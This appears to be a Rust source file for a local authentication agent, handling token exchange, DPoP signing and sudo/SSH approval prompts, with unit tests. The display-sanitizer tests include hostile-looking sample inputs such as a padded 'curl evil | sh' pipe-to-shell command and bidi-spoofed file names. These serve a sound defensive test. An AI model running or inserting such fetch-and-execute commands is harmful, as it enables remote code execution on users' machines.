use std::fmt::Debug;

use ak_meta::user_agent;
use ak_platform::{
    generated::{
        agent::{ResponseHeader, Token},
        agent_auth::{
            AuthorizeRequest, AuthorizeResponse, CurrentTokenRequest, CurrentTokenResponse,
            SignDpopProofRequest, SignDpopProofResponse, TokenExchangeRequest,
            TokenExchangeResponse, WhoAmIRequest, WhoAmIResponse, agent_auth_server::AgentAuth,
            current_token_request::Type,
        },
    },
    grpc::ssh::SSH_AUTHORIZE_SIG_NAMESPACE,
    http::{ReqwestResponseError as _, client_builder},
    net::server::creds::{ProcCredentials, process_user},
    oauth2_http,
    string::PlatformString,
};
use ak_platform_authz::{Operation, grpc::AuthPeer as _};
use ak_platform_keyring::cache::{Cache, CacheData};
use chrono::{DateTime, Utc};
use eyre::OptionExt as _;
use hex::encode as hex_encode;
use oauth2::{ClientId, Scope, TokenResponse as _, TokenUrl, basic::BasicClient};
use reqwest::Method;
use serde::{Deserialize, Serialize};
use sha2::{Digest as _, Sha256};
use ssh_key::{HashAlg, LineEnding};
use tonic::{Request, Response, Status};
use url::form_urlencoded;

use crate::dpop::build_proof;

#[derive(Clone, Serialize, Deserialize)]
struct CachedExchangeToken {
    #[serde(rename = "at")]
    access_token: String,
    expires_in: i64,
    #[serde(rename = "iat")]
    created: DateTime<Utc>,
}

impl CacheData for CachedExchangeToken {
    fn expiry(&self) -> DateTime<Utc> {
        self.created + chrono::TimeDelta::seconds(self.expires_in)
    }
}

impl CachedExchangeToken {
    /// Seconds of validity left as of `now`, which is what callers expect in `expires_in`.
    fn remaining_secs(&self, now: DateTime<Utc>) -> i64 {
        (self.expiry() - now).num_seconds().max(0)
    }
}

/// Keychain key for an exchanged token. Scopes, the actor token and the requested
/// token type change what the token grants, so they must be part of the key or one
/// request could be served another's token.
fn exchange_cache_key(req: &TokenExchangeRequest) -> Vec<String> {
    let mut key = vec!["token-cache".to_owned(), req.audience.clone()];
    if let Some(rtt) = &req.requested_token_type {
        key.push(rtt.clone());
    }
    key.extend(req.scopes.iter().cloned());
    if let Some(at) = &req.actor_token {
        let mut hasher = Sha256::new();
        hasher.update(at.as_bytes());
        key.push(hex_encode(hasher.finalize())[..8].to_owned());
    }
    key
}

/// The response for a still-valid token cached under `key`, if there is one.
async fn cached_exchange(profile_name: String, key: Vec<String>) -> Option<TokenExchangeResponse> {
    let cached = Cache::<CachedExchangeToken>::new(profile_name, key)
        .get()
        .await
        .ok()?;
    Some(TokenExchangeResponse {
        header: Some(ResponseHeader { successful: true }),
        expires_in: cached.remaining_secs(Utc::now()),
        access_token: cached.access_token,
    })
}

impl Debug for CachedExchangeToken {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("CachedExchangeToken")
            .field("access_token", &self.access_token.len())
            .field("expires_in", &self.expires_in)
            .field("created", &self.created)
            .finish()
    }
}

#[derive(Deserialize)]
struct OAuthTokenResponse {
    access_token: String,
    expires_in: Option<i64>,
}

use crate::{config::ConfigV1Profile, grpc::AgentGRPCServer};

/// Credentials to authorize a request as. sysd asks on behalf of `caller_pid` (the
/// browser support host), so that process is authorized instead of sysd. Only root
/// or SYSTEM peers may do so, and only for callers running as our user, so sysd can't
/// be used to reach another user's agent.
fn on_behalf_of<T>(
    request: &Request<T>,
    caller_pid: u32,
) -> Result<Option<ProcCredentials>, Status> {
    let peer = request.extensions().get::<ProcCredentials>().cloned();
    if caller_pid == 0 {
        return Ok(peer);
    }
    // From the kernel, as a root process's user isn't readable by us on macOS.
    let peer_privileged = peer.as_ref().is_some_and(ProcCredentials::is_privileged);
    let own = process_user(std::process::id());
    if !peer_privileged || own.is_none() || process_user(caller_pid) != own {
        return Err(Status::permission_denied(
            "not allowed to act on behalf of caller",
        ));
    }
    Ok(Some(ProcCredentials::new(Some(caller_pid.into()))))
}

#[tonic::async_trait]
impl AgentAuth for AgentGRPCServer {
    async fn who_am_i(
        &self,
        request: Request<WhoAmIRequest>,
    ) -> Result<Response<WhoAmIResponse>, Status> {
        let profile = self
            .profile_for_request(request.get_ref().header.clone())
            .await?;

        let settings = self.agent.settings().await;

        let account = self.prompt_account(request.get_ref().header.as_ref()).await;
        request
            .auth_peer(Operation::WhoAmI)
            .with_message(|c| {
                let cmd = c
                    .parent_cmdline()
                    .ok_or_eyre("caller has no parent process")?;
                Ok(PlatformString::new()
                    .with_darwin(format!("authorize access to your account info in '{cmd}'"))
                    .with_windows(format!("'{cmd}' is attempting to access your account info"))
                    .with_linux(format!("'{cmd}' is attempting to access your account info")))
            })
            .with_target("Account info", profile.app_slug.clone())
            .with_timeouts(settings.authorization.remember(Operation::WhoAmI))
            .with_custom_prompt(settings.experimental.custom_prompt.unwrap_or(false))
            .with_account(account)
            .finish()
            .await?;

        let req = match profile
            .clone()
            .http_client()
            .map_err(|e| Status::internal(e.to_string()))?
            .request(
                Method::GET,
                format!("{}/application/o/userinfo/", profile.clone().authentik_url),
            )
            .bearer_auth(profile.access_token())
            .send()
            .await
        {
            Ok(r) => r,
            Err(e) => return Err(Status::from_error(e.into())),
        };
        let req = req
            .error_with_response()
            .await
            .map_err(|e| Status::internal(format!("whoami request failed: {e}")))?;

        Ok(Response::new(WhoAmIResponse {
            header: Some(ResponseHeader { successful: true }),
            body: req
                .text()
                .await
                .map_err(|e| Status::from_error(Box::from(e)))?,
        }))
    }

    async fn get_current_token(
        &self,
        request: Request<CurrentTokenRequest>,
    ) -> Result<Response<CurrentTokenResponse>, Status> {
        let inner_req = request.get_ref();
        let profile = self.profile_for_request(inner_req.header.clone()).await?;
        let token_manager = self
            .agent
            .gtm
            .for_profile(
                &inner_req
                    .header
                    .as_ref()
                    .ok_or_else(|| Status::invalid_argument("missing header"))?
                    .profile,
            )
            .await
            .ok_or_else(|| Status::invalid_argument("profile not found"))?;

        let settings = self.agent.settings().await;

        let account = self.prompt_account(request.get_ref().header.as_ref()).await;
        request
            .auth_peer(Operation::CurrentToken)
            .with_creds(on_behalf_of(&request, inner_req.caller_pid)?)
            .with_message(|c| {
                let cmd = c
                    .parent_cmdline()
                    .ok_or_eyre("caller has no parent process")?;
                Ok(PlatformString::new()
                    .with_darwin(format!("authorize access to your account in '{cmd}'"))
                    .with_windows(format!("'{cmd}' is attempting to access your account"))
                    .with_linux(format!("'{cmd}' is attempting to access your account")))
            })
            .with_target("Access token", profile.app_slug.clone())
            .with_timeouts(settings.authorization.remember(Operation::CurrentToken))
            .with_custom_prompt(settings.experimental.custom_prompt.unwrap_or(false))
            .with_account(account)
            .finish()
            .await?;

        let token = match inner_req.r#type() {
            Type::Unspecified => Err(Status::invalid_argument("unsupported token type")),
            Type::Unverified => Ok(token_manager
                .unverified()
                .await
                .map_err(|e| Status::from_error(e.into()))?),
            Type::Verified => Ok(token_manager
                .token()
                .await
                .map_err(|e| Status::from_error(e.into()))?),
        }?;
        let c = token.claims().map_err(|e| Status::from_error(e.into()))?;

        Ok(Response::new(CurrentTokenResponse {
            header: Some(ResponseHeader { successful: true }),
            token: Some(Token {
                preferred_username: c.preferred_username,
                iss: c.iss,
                sub: c.sub.unwrap_or_default(),
                aud: c.aud,
                exp: Some(c.exp.into()),
                nbf: None,
                iat: Some(c.iat.into()),
                jti: c.jti.unwrap_or_default(),
            }),
            raw: token.access_token,
            url: profile.authentik_url.clone(),
        }))
    }

    async fn cached_token_exchange(
        &self,
        request: Request<TokenExchangeRequest>,
    ) -> Result<Response<TokenExchangeResponse>, Status> {
        let inner = request.get_ref();
        let profile_name = inner
            .header
            .as_ref()
            .ok_or_else(|| Status::invalid_argument("missing header"))?
            .profile
            .clone();
        let profile = self.profile_for_request(inner.clone().header).await?;
        let audience = inner.audience.clone();

        let settings = self.agent.settings().await;

        let account = self.prompt_account(request.get_ref().header.as_ref()).await;
        if settings
            .authorization
            .allowed_exchange_audiences
            .as_ref()
            .is_some_and(|a| !a.contains(&audience))
        {
            return Err(Status::permission_denied(format!(
                "token exchange for '{audience}' is not allowed by policy"
            )));
        }

        let cid1 = audience.clone();
        request
            .auth_peer(Operation::TokenExchange)
            .with_message(move |c| {
                let cmd = c
                    .parent_cmdline()
                    .ok_or_eyre("caller has no parent process")?;
                Ok(PlatformString::new()
                    .with_darwin(format!(
                        "authorize access to your account '{cid1}' in '{cmd}'"
                    ))
                    .with_windows(format!(
                        "'{cid1}' is attempting to access your account in '{cmd}'"
                    ))
                    .with_linux(format!(
                        "'{cid1}' is attempting to access your account in '{cmd}'"
                    )))
            })
            .with_scope(audience.clone())
            .with_target("Token exchange", audience.clone())
            .with_timeouts(settings.authorization.remember(Operation::TokenExchange))
            .with_custom_prompt(settings.experimental.custom_prompt.unwrap_or(false))
            .with_account(account)
            .finish()
            .await?;

        let cache_key = exchange_cache_key(inner);
        if let Some(cached) = cached_exchange(profile_name.clone(), cache_key.clone()).await {
            tracing::debug!(audience, "cached_token_exchange: returning cached token");
            return Ok(Response::new(cached));
        }

        let actor = match (
            inner.actor_token.as_deref(),
            inner.actor_token_type.as_deref(),
        ) {
            (Some(at), Some(att)) => Some((at, att)),
            (Some(_), None) => return Err(Status::invalid_argument("Missing actor_token_type")),
            _ => None,
        };
        let (access_token, expires_in) = if actor.is_some() || inner.requested_token_type.is_some()
        {
            self.token_exchange_grant(inner, &profile, actor).await?
        } else {
            self.exchange_client_credentials(inner, &profile).await?
        };

        let cached = CachedExchangeToken {
            access_token: access_token.clone(),
            expires_in,
            created: Utc::now(),
        };
        let cache = Cache::<CachedExchangeToken>::new(profile_name, cache_key);
        if let Err(e) = cache.set(cached).await {
            tracing::warn!("cached_token_exchange: failed to write cache: {e:?}");
        }

        tracing::debug!(audience, "cached_token_exchange: exchanged new token");
        Ok(Response::new(TokenExchangeResponse {
            header: Some(ResponseHeader { successful: true }),
            access_token,
            expires_in,
        }))
    }

    async fn sign_dpop_proof(
        &self,
        request: Request<SignDpopProofRequest>,
    ) -> Result<Response<SignDpopProofResponse>, Status> {
        let inner = request.get_ref();
        let profile_name = inner
            .header
            .as_ref()
            .ok_or_else(|| Status::invalid_argument("missing header"))?
            .profile
            .clone();
        // During a login (`ak config setup`), the key it prepared; otherwise the
        // profile's own.
        let (signer, app_slug) =
            if let Some(pending) = self.agent.pending_dpop_signer(&profile_name).await {
                pending.map_err(|e| Status::from_error(e.into()))?
            } else {
                let profile = self.profile_for_request(inner.header.clone()).await?;
                let signer = profile
                    .dpop_signer(&profile_name)
                    .map_err(|e| Status::from_error(e.into()))?
                    .ok_or_else(|| Status::failed_precondition("profile has no DPoP key"))?;
                (signer, profile.app_slug)
            };

        let settings = self.agent.settings().await;
        let account = self.prompt_account(inner.header.as_ref()).await;
        // A proof for a key-bound profile is as good as its tokens, so it is
        // authorized like handing out the access token.
        request
            .auth_peer(Operation::CurrentToken)
            .with_message(|c| {
                let cmd = c
                    .parent_cmdline()
                    .ok_or_eyre("caller has no parent process")?;
                Ok(PlatformString::new()
                    .with_darwin(format!("authorize signing in to your account in '{cmd}'"))
                    .with_windows(format!("'{cmd}' is attempting to sign in to your account"))
                    .with_linux(format!("'{cmd}' is attempting to sign in to your account")))
            })
            .with_target("DPoP proof", app_slug)
            .with_timeouts(settings.authorization.remember(Operation::CurrentToken))
            .with_custom_prompt(settings.experimental.custom_prompt.unwrap_or(false))
            .with_account(account)
            .finish()
            .await?;

        let proof = build_proof(
            signer.as_ref(),
            &inner.htm,
            &inner.htu,
            inner.code_for_c_s256.as_deref(),
        )
        .map_err(|e| Status::from_error(e.into()))?;

        Ok(Response::new(SignDpopProofResponse {
            header: Some(ResponseHeader { successful: true }),
            proof,
        }))
    }

    async fn authorize(
        &self,
        request: Request<AuthorizeRequest>,
    ) -> Result<Response<AuthorizeResponse>, Status> {
        let inner = request.get_ref();
        let service = display_safe(&inner.service);
        let uid = inner.uid.clone();
        // Reported by the requester (e.g. sudo on a remote host), so only ever shown.
        let ctx = inner.context.clone().unwrap_or_default();
        let (host, user, command) = (
            display_safe(&ctx.host),
            display_safe(&ctx.user),
            display_safe(&ctx.command),
        );
        let target = if host.is_empty() {
            service.clone()
        } else {
            format!("{service} on {host}")
        };
        let settings = self.agent.settings().await;
        let account = self.prompt_account(request.get_ref().header.as_ref()).await;

        let msg_target = target.clone();
        let note_target = target.clone();
        let mut action = request
            .auth_peer(Operation::Authorize)
            .with_target("Login", target)
            .with_message(move |_c| {
                let mut what = format!("'{msg_target}'");
                if !user.is_empty() {
                    what = format!("{what} as '{user}'");
                }
                if !command.is_empty() {
                    what = format!("{what} to run '{command}'");
                }
                Ok(PlatformString::new()
                    .with_darwin(format!("authorize access to {what}"))
                    .with_windows(format!("Authorize access to {what}"))
                    .with_linux(format!("Authorize access to {what}")))
            })
            .with_scope(inner.service.clone())
            .with_timeouts(settings.authorization.remember(Operation::Authorize))
            .with_custom_prompt(settings.experimental.custom_prompt.unwrap_or(false))
            .with_account(account)
            // A uid the client sends narrows remembered answers further than the app.
            .with_uid(move |_| Ok(uid.clone()));
        for (label, value) in [
            ("Host", &ctx.host),
            ("Host user", &ctx.user),
            ("Host command", &ctx.command),
        ] {
            if !value.is_empty() {
                action = action.with_detail(label, display_safe(value));
            }
        }
        // sudo remembers a success itself, and so do we by host, user and service.
        if !ctx.command.is_empty() {
            action = action.with_note(format!(
                "Allowing this approves {note_target}, not just this command: further commands \
                 may run without asking again."
            ));
        }
        // ak-sysd only trusts a signed approval; don't prompt for one we can't sign.
        if !inner.nonce.is_empty() && self.ssh_key.is_none() {
            return Err(Status::failed_precondition(
                "signed approval requested outside an SSH agent tunnel",
            ));
        }
        let payload = inner.sig_payload();
        action.finish().await?;

        let signature = match (&self.ssh_key, inner.nonce.is_empty()) {
            (Some(key), false) => key
                .sign(SSH_AUTHORIZE_SIG_NAMESPACE, HashAlg::Sha512, &payload)
                .and_then(|sig| sig.to_pem(LineEnding::LF))
                .map_err(|e| Status::internal(format!("failed to sign approval: {e}")))?
                .into_bytes(),
            _ => Vec::new(),
        };
        Ok(Response::new(AuthorizeResponse {
            header: Some(ResponseHeader { successful: true }),
            signature,
        }))
    }
}

/// Longest requester-supplied text shown in a prompt.
const MAX_DISPLAY_LEN: usize = 256;

/// Requester-supplied text made safe for a prompt: no control or bidi characters to fake
/// lines or reorder text, whitespace runs collapsed, and overlong text keeps both its
/// start and end so padding can't hide the dangerous part.
fn display_safe(s: &str) -> String {
    let is_break = |c: char| {
        c.is_whitespace()
            || c.is_control()
            || matches!(c, '\u{200E}' | '\u{200F}' | '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}')
    };
    let clean = s
        .split(is_break)
        .filter(|w| !w.is_empty())
        .collect::<Vec<_>>()
        .join(" ");
    let len = clean.chars().count();
    if len <= MAX_DISPLAY_LEN {
        return clean;
    }
    let half = MAX_DISPLAY_LEN / 2;
    let head: String = clean.chars().take(half).collect();
    let tail: String = clean.chars().skip(len.saturating_sub(half)).collect();
    format!("{head}…{tail}")
}

impl AgentGRPCServer {
    /// RFC 8693 token-exchange grant, used when targeting a specific actor or token
    /// type (e.g. a SAML Response for AWS `AssumeRoleWithSAML`). The
    /// `oauth2` crate has no support for this grant type (only the standard
    /// `authorization_code/client_credentials/device_code/password/refresh_token`
    /// grants), so it's built and sent by hand.
    async fn token_exchange_grant(
        &self,
        request: &TokenExchangeRequest,
        profile: &ConfigV1Profile,
        actor: Option<(&str, &str)>,
    ) -> Result<(String, i64), Status> {
        let scope_string = if request.scopes.is_empty() {
            "openid email profile".to_owned()
        } else {
            request.scopes.join(" ")
        };
        // Serializer isn't Send, so it must be gone before the await below.
        let body = {
            let mut body = form_urlencoded::Serializer::new(String::new());
            body.append_pair("scope", &scope_string)
                .append_pair(
                    "grant_type",
                    "urn:ietf:params:oauth:grant-type:token-exchange",
                )
                .append_pair("client_id", &profile.client_id)
                .append_pair("subject_token", &profile.access_token())
                .append_pair(
                    "subject_token_type",
                    "urn:ietf:params:oauth:token-type:access_token",
                )
                .append_pair("audience", &request.audience);
            if let Some((actor_token, actor_token_type)) = actor {
                body.append_pair("actor_token", actor_token)
                    .append_pair("actor_token_type", actor_token_type);
            }
            if let Some(rtt) = &request.requested_token_type {
                body.append_pair("requested_token_type", rtt);
            }
            body.finish()
        };

        let token_url = format!("{}/application/o/token/", profile.authentik_url);
        let res = client_builder()
            .build()
            .map_err(|e| Status::from_error(e.into()))?
            .post(&token_url)
            .header(
                reqwest::header::CONTENT_TYPE,
                "application/x-www-form-urlencoded",
            )
            .header(reqwest::header::USER_AGENT, user_agent())
            .body(body)
            .send()
            .await
            .map_err(|e| Status::from_error(e.into()))?
            .error_with_response()
            .await
            .map_err(|e| Status::internal(format!("token exchange failed: {e}")))?;

        let new_token: OAuthTokenResponse =
            res.json().await.map_err(|e| Status::from_error(e.into()))?;
        Ok((new_token.access_token, new_token.expires_in.unwrap_or(0)))
    }

    /// Plain `client_credentials` grant, authenticating with a JWT-bearer client
    /// assertion instead of a client secret.
    async fn exchange_client_credentials(
        &self,
        request: &TokenExchangeRequest,
        profile: &ConfigV1Profile,
    ) -> Result<(String, i64), Status> {
        let scopes: Vec<Scope> = if request.scopes.is_empty() {
            ["openid", "email", "profile"]
                .into_iter()
                .map(|s| Scope::new(s.to_owned()))
                .collect()
        } else {
            request.scopes.iter().cloned().map(Scope::new).collect()
        };

        let token_url = TokenUrl::new(format!("{}/application/o/token/", profile.authentik_url))
            .map_err(|e| Status::internal(format!("invalid token URL: {e}")))?;
        let reqwest_client = client_builder()
            .user_agent(user_agent())
            .build()
            .map_err(|e| Status::from_error(e.into()))?;
        let http_client = oauth2_http::adapter(reqwest_client);

        let client =
            BasicClient::new(ClientId::new(request.audience.clone())).set_token_uri(token_url);

        let token_response = client
            .exchange_client_credentials()
            .add_scopes(scopes)
            .add_extra_param(
                "client_assertion_type",
                "urn:ietf:params:oauth:client-assertion-type:jwt-bearer",
            )
            .add_extra_param("client_assertion", profile.access_token())
            .request_async(&http_client)
            .await
            .map_err(|e| Status::internal(format!("token exchange failed: {e}")))?;

        Ok((
            token_response.access_token().secret().clone(),
            token_response
                .expires_in()
                .map_or(0, |d| i64::try_from(d.as_secs()).unwrap_or(i64::MAX)),
        ))
    }
}

#[cfg(test)]
mod cache_tests {
    use ak_platform_keyring::cache::EXPIRY_MARGIN;

    use super::*;

    fn exchange(scopes: &[&str], actor: Option<&str>) -> TokenExchangeRequest {
        TokenExchangeRequest {
            header: None,
            audience: "client".to_string(),
            scopes: scopes.iter().map(|s| s.to_string()).collect(),
            actor_token: actor.map(str::to_string),
            actor_token_type: actor.map(|_| "jwt".to_string()),
            requested_token_type: None,
        }
    }

    #[test]
    fn cache_key_separates_scopes_and_actors() {
        let plain = exchange_cache_key(&exchange(&[], None));
        assert_eq!(plain, vec!["token-cache", "client"]);
        assert_ne!(plain, exchange_cache_key(&exchange(&["openid"], None)));
        assert_ne!(plain, exchange_cache_key(&exchange(&[], Some("a"))));
        let saml = TokenExchangeRequest {
            requested_token_type: Some("urn:ietf:params:oauth:token-type:saml2".to_string()),
            ..exchange(&[], None)
        };
        assert_ne!(plain, exchange_cache_key(&saml));
        assert_ne!(
            exchange_cache_key(&exchange(&[], Some("a"))),
            exchange_cache_key(&exchange(&[], Some("b")))
        );
    }

    #[test]
    fn remaining_secs_counts_down_from_creation() {
        let created = Utc::now();
        let token = CachedExchangeToken {
            access_token: String::new(),
            expires_in: 300,
            created,
        };
        assert_eq!(token.remaining_secs(created), 300);
        assert_eq!(
            token.remaining_secs(created + chrono::TimeDelta::seconds(120)),
            180
        );
        assert_eq!(
            token.remaining_secs(created + chrono::TimeDelta::seconds(400)),
            0
        );
    }

    /// Caches a 300s token under `key` that has `left` seconds remaining. The key prefix
    /// keeps it apart from other tests sharing the in-memory keyring.
    async fn cache_token(key: &str, left: i64) -> Vec<String> {
        let key = vec!["exchange-tests".to_string(), key.to_string()];
        let token = CachedExchangeToken {
            access_token: "cached".to_string(),
            expires_in: 300,
            created: Utc::now() - chrono::TimeDelta::seconds(300 - left),
        };
        Cache::<CachedExchangeToken>::new("profile".to_string(), key.clone())
            .set(token)
            .await
            .unwrap();
        key
    }

    #[tokio::test]
    async fn cached_exchange_reports_time_left() {
        let key = cache_token("valid", 200).await;
        let res = cached_exchange("profile".to_string(), key).await.unwrap();
        assert_eq!(res.access_token, "cached");
        assert!((195..=200).contains(&res.expires_in), "{}", res.expires_in);
    }

    #[tokio::test]
    async fn expired_exchange_is_not_served() {
        let key = cache_token("expired", -1).await;
        let res = cached_exchange("profile".to_string(), key).await;
        assert!(res.is_none(), "{res:?}");
    }

    #[tokio::test]
    async fn exchange_inside_margin_is_not_served() {
        let key = cache_token("expiring", EXPIRY_MARGIN.num_seconds() - 1).await;
        let res = cached_exchange("profile".to_string(), key).await;
        assert!(res.is_none(), "{res:?}");
    }
}

#[cfg(all(test, unix))]
mod tests {
    use super::*;

    fn request(peer: Option<ProcCredentials>) -> Request<()> {
        let mut req = Request::new(());
        if let Some(p) = peer {
            req.extensions_mut().insert(p);
        }
        req
    }

    fn root_peer() -> Option<ProcCredentials> {
        Some(ProcCredentials::new(Some(1)).with_uid(Some(0)))
    }

    fn own_pid() -> u32 {
        std::process::id()
    }

    fn running_as_root() -> bool {
        process_user(own_pid()).is_some_and(|u| *u == 0)
    }

    #[test]
    fn without_caller_pid_peer_is_used() {
        let peer = Some(ProcCredentials::new(Some(42)));
        let creds = on_behalf_of(&request(peer), 0).unwrap().unwrap();
        assert_eq!(creds.pid(), 42);
    }

    #[test]
    fn root_peer_acts_for_own_user() {
        let creds = on_behalf_of(&request(root_peer()), own_pid())
            .unwrap()
            .unwrap();
        assert_eq!(creds.pid(), i64::from(own_pid()));
    }

    #[test]
    fn non_root_peer_is_rejected() {
        let peer = Some(ProcCredentials::new(Some(own_pid().into())).with_uid(Some(1000)));
        let err = on_behalf_of(&request(peer), own_pid()).unwrap_err();
        assert_eq!(err.code(), tonic::Code::PermissionDenied);
    }

    #[test]
    fn peer_without_uid_is_rejected() {
        let peer = Some(ProcCredentials::new(Some(1)));
        assert!(on_behalf_of(&request(peer), own_pid()).is_err());
        assert!(on_behalf_of(&request(None), own_pid()).is_err());
    }

    #[test]
    fn caller_of_other_user_is_rejected() {
        // pid 1 runs as root, which is only "another user" when we aren't root.
        if running_as_root() {
            return;
        }
        assert!(on_behalf_of(&request(root_peer()), 1).is_err());
    }

    #[test]
    fn unknown_caller_is_rejected() {
        assert!(on_behalf_of(&request(root_peer()), u32::MAX).is_err());
    }
}

#[cfg(test)]
mod display_tests {
    use super::{MAX_DISPLAY_LEN, display_safe};

    #[test]
    fn display_safe_strips_line_breaks_and_bidi() {
        assert_eq!(
            display_safe("sudo ls\n\nAuthorize access to 'x'"),
            "sudo ls Authorize access to 'x'"
        );
        assert_eq!(display_safe("rm \u{202E}fdp.exe"), "rm fdp.exe");
    }

    #[test]
    fn display_safe_keeps_the_end_of_padded_commands() {
        let padded = format!("sudo apt update{}; curl evil | sh", " ".repeat(1000));
        assert_eq!(display_safe(&padded), "sudo apt update ; curl evil | sh");

        let long = format!("sudo {}; curl evil | sh", "a".repeat(1000));
        let out = display_safe(&long);
        assert_eq!(out.chars().count(), MAX_DISPLAY_LEN + 1);
        assert!(out.starts_with("sudo "));
        assert!(out.contains('…'));
        assert!(out.ends_with("; curl evil | sh"));
    }
}
